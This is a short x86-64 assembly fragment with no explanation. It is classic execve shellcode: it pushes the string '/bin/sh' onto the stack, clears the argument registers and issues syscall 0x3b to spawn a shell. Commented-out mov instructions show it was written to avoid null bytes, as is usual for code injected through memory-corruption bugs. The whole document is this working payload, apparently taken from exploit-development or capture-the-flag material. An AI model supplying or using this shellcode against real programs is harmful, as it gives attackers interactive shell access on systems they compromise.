; mov rax, 0x68732f6e69622f
; push rax
push 0x68732f
pop rax
shl rax, 32

push 0x6e69622f        
pop rcx
or rax, rcx
push rax

; mov rdi, rsp
push rsp
pop rdi

xor rsi, rsi
xor rdx, rdx
; mov rax, 0x3b
push 0x3b
pop rax

syscall